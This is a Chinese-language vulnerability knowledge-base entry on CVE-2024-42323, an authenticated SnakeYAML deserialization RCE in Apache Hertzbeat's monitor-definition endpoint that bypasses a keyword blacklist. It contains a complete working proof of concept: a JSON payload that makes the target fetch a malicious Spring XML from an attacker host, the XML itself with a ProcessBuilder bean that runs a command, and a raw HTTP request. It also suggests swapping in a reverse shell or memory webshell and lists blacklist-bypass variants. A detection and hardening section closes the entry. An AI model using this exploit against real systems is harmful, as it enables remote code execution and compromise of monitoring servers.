---
id: web-java-component-hertzbeat-snakeyaml-define-classpathxml-rce
title: Apache Hertzbeat 监控类型 YAML 定义接口 SnakeYAML 反序列化：关键字黑名单（ScriptEngineManager/URLClassLoader）被 ClassPathXmlApplicationContext 远程 XML 标签绕过（CVE-2024-42323）
type: scenario
domain: web
path: web/java/component
technique: hertzbeat-snakeyaml-define-classpathxml-remote-xml-rce
tags:
- java
- hertzbeat
- snakeyaml
- deserialization
- yaml
- blacklist-bypass
- spring
- classpathxmlapplicationcontext
- rce
- monitoring
cve:
- CVE-2024-42323
severity: high
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1085
  verified_at: '2026-12-12T19:17:57+08:00'
  notes: 已对照原文与11张图核对；RISKY_STR_ARR两关键字、ClassPathXmlApplicationContext远程XML、ProcessBuilder touch /tmp/pwned与parse yml error后副作用均与原文一致；原文未给版本区间，affected_versions留空
url: /docs/web/java/component/web-java-component-hertzbeat-snakeyaml-define-classpathxml-rce/
draft: false
kb_aliases:
- Hertzbeat SnakeYaml 反序列化
- CVE-2024-42323
- /api/apps/define/yml RCE
- SnakeYAML 关键字黑名单绕过
- ClassPathXmlApplicationContext 远程 XML
- RISKY_STR_ARR 绕过
---

## 一句话结论

Hertzbeat 的监控类型定义接口 `/api/apps/define/yml` 把用户提交的 `define` 字段交给 SnakeYAML 默认构造器解析，防护仅用 `contains` 检查字符串是否含 `ScriptEngineManager`、`URLClassLoader` 两个关键字；改用 `!!org.springframework.context.support.ClassPathXmlApplicationContext ["http://attacker/hack.xml"]` 标签即可绕过——解析 YAML 时构造器会从攻击者 HTTP 拉取 Spring XML 并按 bean 定义实例化 `ProcessBuilder`（`init-method="start"`），在目标上执行命令。

## 原理

- **入口与过滤**：`AppController.newAppDefineYml`（`POST /api/apps/define/yml`）接收 JSON `{"define":"<yaml>"}`，先遍历 `RISKY_STR_ARR = {"ScriptEngineManager","URLClassLoader"}` 对 `define` 做 `String.contains` 子串匹配，命中则返回 "can not has malicious remote script"，否则进入 `appService.applyMonitorDefineYml` 解析该 YAML。
- **SnakeYAML 默认构造器**：`Yaml.load`/`loadAs` 的默认 Constructor 支持 `!!全限定类名` 全局标签，会按标签实例化任意类并按 YAML 结构注入属性——这本身就是反序列化型 RCE 面；黑名单只是两个类名字符串，不是类型白名单，任何不包含这两个子串的危险类都能通过。
- **ClassPathXmlApplicationContext 标签**：`org.springframework.context.support.ClassPathXmlApplicationContext(String configLocation)` 构造器把参数当资源位置加载 Spring XML 并立即刷新上下文（实例化所有 bean）。YAML 解析到该标签时直接触发构造器，目标向 `http://attacker/hack.xml` 发起请求；XML 中用 `<bean class="java.lang.ProcessBuilder" init-method="start">` 加构造参数（`touch`、`/tmp/pwned`）即可在上下文初始化时启动进程。
- **为什么选它**：黑名单针对的是 `ScriptEngineManager`（JNDI/脚本引擎链）与 `URLClassLoader`（远程类加载链），而 `ClassPathXmlApplicationContext` 类名不含这两个子串；目标为 JDK11 的 JRE Docker 环境时，依赖 LDAP/JNDI 的链受限，Spring XML 远程加载不依赖 LDAP，是可行的替代出口。
- **成功判定**：请求响应可能返回 `parse yml error: Cannot create property=category for JavaBean=...`——YAML 实例化出的上下文对象与业务 JavaBean 的 `category` 属性不匹配导致映射失败，但**副作用（拉取 XML、启动进程）已经在解析阶段发生**。文章实测攻击者 HTTP 服务收到 `GET /hack.xml`，且目标上 `/tmp/pwned` 被创建。

## 触发条件

- 目标为存在该接口与关键字过滤的 Hertzbeat 版本（2024 年上半年报告的问题，项目当时尚未进入 Apache 孵化）。
- 攻击者能登录后台或持有可用 Bearer Token（文章请求携带 Authorization JWT；默认口令未改时门槛很低）。
- classpath 含 Spring（Hertzbeat 自身依赖），`ClassPathXmlApplicationContext` 可实例化。
- 目标可出网访问攻击者的 HTTP 服务（提供恶意 Spring XML）。

## 利用步骤

1. 准备攻击者 HTTP 服务，托管 `hack.xml`（ProcessBuilder bean，`init-method="start"`）。
2. 向 `/api/apps/define/yml` 发送 `{"define":"category: !!org.springframework.context.support.ClassPathXmlApplicationContext [\"http://attacker:8000/hack.xml\"]"}`，携带登录后的 Authorization。
3. 观察 HTTP 日志收到 XML 请求、目标侧命令效果出现（文章用 `touch /tmp/pwned` 验证）。
4. 将命令换成反弹 shell 或写内存马亦可；无需依赖响应包回显。

## PoC

请求体：

```json
{
  "define": "category: !!org.springframework.context.support.ClassPathXmlApplicationContext [\"http://192.168.5.164:8000/hack.xml\"]"
}
```

恶意 Spring XML：

```xml
<beans xmlns="http://www.springframework.org/schema/beans"
       xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
       xsi:schemaLocation="http://www.springframework.org/schema/beans
                           http://www.springframework.org/schema/beans/spring-beans.xsd">
  <bean id="pb" class="java.lang.ProcessBuilder" init-method="start">
    <constructor-arg>
      <list>
        <value>touch</value>
        <value>/tmp/pwned</value>
      </list>
    </constructor-arg>
  </bean>
</beans>
```

发送：

```http
POST /api/apps/define/yml HTTP/1.1
Host: target:1157
Authorization: Bearer <token>
Content-Type: application/json

{"define":"category: !!org.springframework.context.support.ClassPathXmlApplicationContext [\"http://attacker:8000/hack.xml\"]"}
```

## 变体与关联

- 该出口（远程 Spring XML/ProcessBuilder bean）与 OGNL、Jackson 场景共用：[[web-java-expression-ognl-classpathxmlapplicationcontext-remote-xml-rce]]、[[web-java-deser-jackson-cve-2017-17485-classpathxmlapplicationcontext-spel-rce]]。
- SnakeYAML 其它黑名单绕过：[[web-java-deserialization-snakeyaml-loadas-blacklist-double-encode-file-xml]]（含 `ClassPath` 关键字时用双重 URL 编码，另有 file:// 临时 XML 无出网变体）、[[web-java-deser-snakeyaml-full-tag-c3p0-useroverrides]]（只禁 `!!` 时用全写标签 + c3p0 二次反序列化）、[[web-java-deser-snakeyaml-jndi-setter-gadget-inventory]]（JNDI setter 类清单）。
- 变体方向：若只禁个别类名，可换其它可实例化且构造器/setter 有副作用的 Spring/业务类；若 XML 出网被禁，可改 file:// + 上传临时文件，或换 JNDI/BCEL 等不出网出口。
- 组件内其它入口：[[web-java-component-hertzbeat-h2-jdbc-url-bypass-rce]]（同产品的 JDBC URL 注入）。

## 检测与防御

- 不要用类名关键字黑名单保护 YAML 解析：改用 SnakeYAML `SafeConstructor`/显式类型白名单，禁止 `!!` 全局标签（仅允许业务 DTO 类型）。
- 原文修复方向：禁止参数可控、为反序列化相关入口增加类白名单；升级到修复版本。
- 检测：`/api/apps/define/yml` 等模板定义接口出现 `!!`、`org.springframework.context.support.ClassPathXmlApplicationContext`、外部 `http(s)://` 资源地址；目标进程向外部发起 XML 拉取；监控模板创建后进程派生异常子进程。
- 加固：修改默认管理员口令、限制后台可达性；限制服务出网并对模板/监控配置变更做审计。
